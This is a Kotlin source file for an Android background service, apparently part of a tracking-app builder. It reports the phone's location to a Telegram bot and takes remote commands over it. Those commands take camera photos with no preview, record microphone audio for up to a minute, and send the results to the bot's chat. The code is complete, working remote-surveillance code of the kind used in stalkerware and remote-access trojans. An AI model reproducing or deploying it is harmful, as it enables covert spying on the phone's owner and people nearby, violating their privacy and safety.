package com.hellbuilder.app

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.graphics.ImageFormat
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.ImageReader
import android.media.MediaRecorder
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.Looper
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import org.json.JSONObject
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

// The background half of the tracking modules: a foreground service that reports
// location to the user's Telegram bot and listens for commands on it.
class HellTrackService : Service() {

    private var worker: Thread? = null
    @Volatile private var running = false
    private var bot: Telegram? = null
    private var offset = 0L
    private var lastSent = 0L
    private var lastLat = 0.0
    private var lastLon = 0.0
    private var locationManager: LocationManager? = null

    private val locationListener = object : LocationListener {
        override fun onLocationChanged(location: Location) {
            onFix(location)
        }
        override fun onProviderEnabled(provider: String) {}
        override fun onProviderDisabled(provider: String) {}
        @Deprecated("Deprecated in Java")
        override fun onStatusChanged(provider: String?, status: Int, extras: android.os.Bundle?) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        running = true
        createChannel()
        val prefs = getSharedPreferences("hell", MODE_PRIVATE)
        val token = prefs.getString("bot_token", "") ?: ""
        val chatId = prefs.getString("bot_chat", "") ?: ""
        if (token.isNotEmpty() && chatId.isNotEmpty()) bot = Telegram(token, chatId)
        startAsForeground()
        startLocation()
        startPolling()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == "stop") {
            stopSelf()
            return START_NOT_STICKY
        }
        return START_STICKY
    }

    override fun onDestroy() {
        running = false
        try {
            locationManager?.removeUpdates(locationListener)
        } catch (e: Exception) {
        }
        worker?.interrupt()
        super.onDestroy()
    }

    private fun types(): Int {
        var mask = 0
        if (Build.VERSION.SDK_INT >= 29) {
            if (granted(Manifest.permission.ACCESS_FINE_LOCATION)) mask = mask or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            if (granted(Manifest.permission.RECORD_AUDIO)) mask = mask or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
            if (granted(Manifest.permission.CAMERA)) mask = mask or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
        }
        return mask
    }

    private fun granted(permission: String): Boolean {
        return ContextCompat.checkSelfPermission(this, permission) == PackageManager.PERMISSION_GRANTED
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(
                NotificationChannel("hell_track", "خدمة التتبع", NotificationManager.IMPORTANCE_LOW)
            )
        }
    }

    private fun notification(): Notification {
        val open = PendingIntent.getActivity(
            this, 0, Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        return NotificationCompat.Builder(this, "hell_track")
            .setSmallIcon(android.R.drawable.ic_menu_mylocation)
            .setContentTitle(getString(R.string.app_name))
            .setContentText("الخدمة شغالة في الخلفية")
            .setOngoing(true)
            .setContentIntent(open)
            .build()
    }

    private fun startAsForeground() {
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ServiceCompat.startForeground(this, 42, notification(), types())
            } else {
                startForeground(42, notification())
            }
        } catch (e: Exception) {
            // Camera/microphone/location types cannot be started from the
            // background on Android 12+. Falling back to a plain service keeps
            // the process alive but the system will refuse those sensors.
            try {
                startForeground(42, notification())
            } catch (e2: Exception) {
            }
        }
    }

    private fun startLocation() {
        if (!granted(Manifest.permission.ACCESS_FINE_LOCATION) && !granted(Manifest.permission.ACCESS_COARSE_LOCATION)) return
        try {
            locationManager = getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val provider = if (locationManager?.isProviderEnabled(LocationManager.GPS_PROVIDER) == true) {
                LocationManager.GPS_PROVIDER
            } else {
                LocationManager.NETWORK_PROVIDER
            }
            locationManager?.requestLocationUpdates(provider, 60000L, 20f, locationListener, Looper.getMainLooper())
            locationManager?.getLastKnownLocation(provider)?.let { onFix(it) }
        } catch (e: Exception) {
        }
    }

    private fun onFix(location: Location) {
        val now = System.currentTimeMillis()
        val moved = distanceMeters(lastLat, lastLon, location.latitude, location.longitude)
        lastLat = location.latitude
        lastLon = location.longitude
        if (now - lastSent < 120000 && moved < 40) return
        lastSent = now
        val stamp = SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(Date(now))
        val caption = "الموقع: " + stamp + "\nhttps://maps.google.com/?q=" + location.latitude + "," + location.longitude
        val t = bot ?: return
        Thread { t.sendLocation(location.latitude, location.longitude, caption) }.start()
    }

    private fun startPolling() {
        worker = Thread {
            while (running) {
                val t = bot
                if (t == null) {
                    Thread.sleep(5000)
                    continue
                }
                val res = t.getUpdates(offset)
                if (res == null) {
                    Thread.sleep(3000)
                    continue
                }
                val arr = res.optJSONArray("result") ?: continue
                for (i in 0 until arr.length()) {
                    val upd = arr.optJSONObject(i) ?: continue
                    offset = upd.optLong("update_id", offset) + 1
                    val msg = upd.optJSONObject("message") ?: continue
                    val chat = msg.optJSONObject("chat")?.optString("id") ?: ""
                    if (chat != chatId()) continue
                    handle(msg.optString("text", "").trim())
                }
            }
        }.also { it.start() }
    }

    private fun chatId(): String = getSharedPreferences("hell", MODE_PRIVATE).getString("bot_chat", "") ?: ""

    private fun handle(command: String) {
        val t = bot ?: return
        val parts = command.split(" ").filter { it.isNotEmpty() }
        if (parts.isEmpty()) return
        when (parts[0].lowercase().trimStart('/')) {
            "loc", "location" -> {
                val lat = lastLat
                val lon = lastLon
                if (lat == 0.0 && lon == 0.0) {
                    t.sendText("لسه مفيش لوكيشن. اتأكد إن صلاحية الموقع مفتوحة.")
                } else {
                    t.sendLocation(lat, lon, "https://maps.google.com/?q=$lat,$lon")
                }
            }
            "photo", "cam" -> Thread { captureAndSend() }.start()
            "mic", "record" -> {
                val seconds = parts.getOrNull(1)?.toIntOrNull() ?: 10
                Thread { recordAndSend(seconds.coerceIn(3, 60)) }.start()
            }
            "stop" -> {
                t.sendText("اتوقفت الخدمة")
                stopSelf()
            }
            else -> t.sendText("أوامر: /loc أو /photo أو /mic 10 أو /stop")
        }
    }

    private fun recordAndSend(seconds: Int) {
        val t = bot ?: return
        if (!granted(Manifest.permission.RECORD_AUDIO)) {
            t.sendText("مفيش صلاحية المايك.")
            return
        }
        var recorder: MediaRecorder? = null
        val out = File(cacheDir, "mic_" + System.currentTimeMillis() + ".m4a")
        try {
            recorder = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(this) else @Suppress("DEPRECATION") MediaRecorder()
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setOutputFile(out.absolutePath)
            recorder.prepare()
            recorder.start()
            Thread.sleep(seconds * 1000L)
            recorder.stop()
            recorder.release()
            recorder = null
            t.sendFile("audio", out, "تسجيل $seconds ثانية")
        } catch (e: Exception) {
            try {
                recorder?.release()
            } catch (e2: Exception) {
            }
            t.sendText("التسجيل فشل: " + e.message)
        } finally {
            out.delete()
        }
    }

    private fun captureAndSend() {
        val t = bot ?: return
        if (!granted(Manifest.permission.CAMERA)) {
            t.sendText("مفيش صلاحية الكاميرا.")
            return
        }
        val bytes = captureJpeg()
        if (bytes == null) {
            t.sendText("مش قادر أفتح الكاميرا.")
            return
        }
        val out = File(cacheDir, "cam_" + System.currentTimeMillis() + ".jpg")
        try {
            out.writeBytes(bytes)
            t.sendFile("photo", out, "صورة من الكاميرا")
        } catch (e: Exception) {
            t.sendText("إرسال الصورة فشل: " + e.message)
        } finally {
            out.delete()
        }
    }

    // Camera2 still capture straight to a JPEG buffer, no preview surface.
    private fun captureJpeg(): ByteArray? {
        val thread = HandlerThread("hell-camera")
        thread.start()
        val handler = Handler(thread.looper)
        val latch = CountDownLatch(1)
        var result: ByteArray? = null
        var device: CameraDevice? = null
        var reader: ImageReader? = null
        try {
            val manager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val id = manager.cameraIdList.firstOrNull { cam ->
                manager.getCameraCharacteristics(cam).get(CameraCharacteristics.LENS_FACING) == CameraCharacteristics.LENS_FACING_BACK
            } ?: manager.cameraIdList.firstOrNull()
            if (id == null) return null
            reader = ImageReader.newInstance(1280, 720, ImageFormat.JPEG, 2)
            reader.setOnImageAvailableListener({ r ->
                try {
                    val image = r.acquireLatestImage()
                    result = image.planes[0].buffer.let { buf ->
                        val arr = ByteArray(buf.remaining())
                        buf.get(arr)
                        arr
                    }
                    image.close()
                } catch (e: Exception) {
                } finally {
                    latch.countDown()
                }
            }, handler)
            val surface = reader.surface
            manager.openCamera(id, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    device = camera
                    try {
                        camera.createCaptureSession(listOf(surface), object : CameraCaptureSession.StateCallback() {
                            override fun onConfigured(session: CameraCaptureSession) {
                                try {
                                    val req = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
                                    req.addTarget(surface)
                                    session.capture(req.build(), null, handler)
                                } catch (e: Exception) {
                                    latch.countDown()
                                }
                            }
                            override fun onConfigureFailed(session: CameraCaptureSession) {
                                latch.countDown()
                            }
                        }, handler)
                    } catch (e: Exception) {
                        latch.countDown()
                    }
                }
                override fun onDisconnected(camera: CameraDevice) {
                    latch.countDown()
                }
                override fun onError(camera: CameraDevice, error: Int) {
                    latch.countDown()
                }
            }, handler)
            latch.await(15, TimeUnit.SECONDS)
        } catch (e: Exception) {
            return null
        } finally {
            try {
                device?.close()
            } catch (e: Exception) {
            }
            try {
                reader?.close()
            } catch (e: Exception) {
            }
            thread.quitSafely()
        }
        return result
    }

    private fun distanceMeters(lat1: Double, lon1: Double, lat2: Double, lon2: Double): Double {
        if (lat1 == 0.0 && lon1 == 0.0) return Double.MAX_VALUE
        val r = 6371000.0
        val dLat = Math.toRadians(lat2 - lat1)
        val dLon = Math.toRadians(lon2 - lon1)
        val a = Math.sin(dLat / 2) * Math.sin(dLat / 2) +
            Math.cos(Math.toRadians(lat1)) * Math.cos(Math.toRadians(lat2)) * Math.sin(dLon / 2) * Math.sin(dLon / 2)
        return 2 * r * Math.asin(Math.sqrt(a))
    }
}
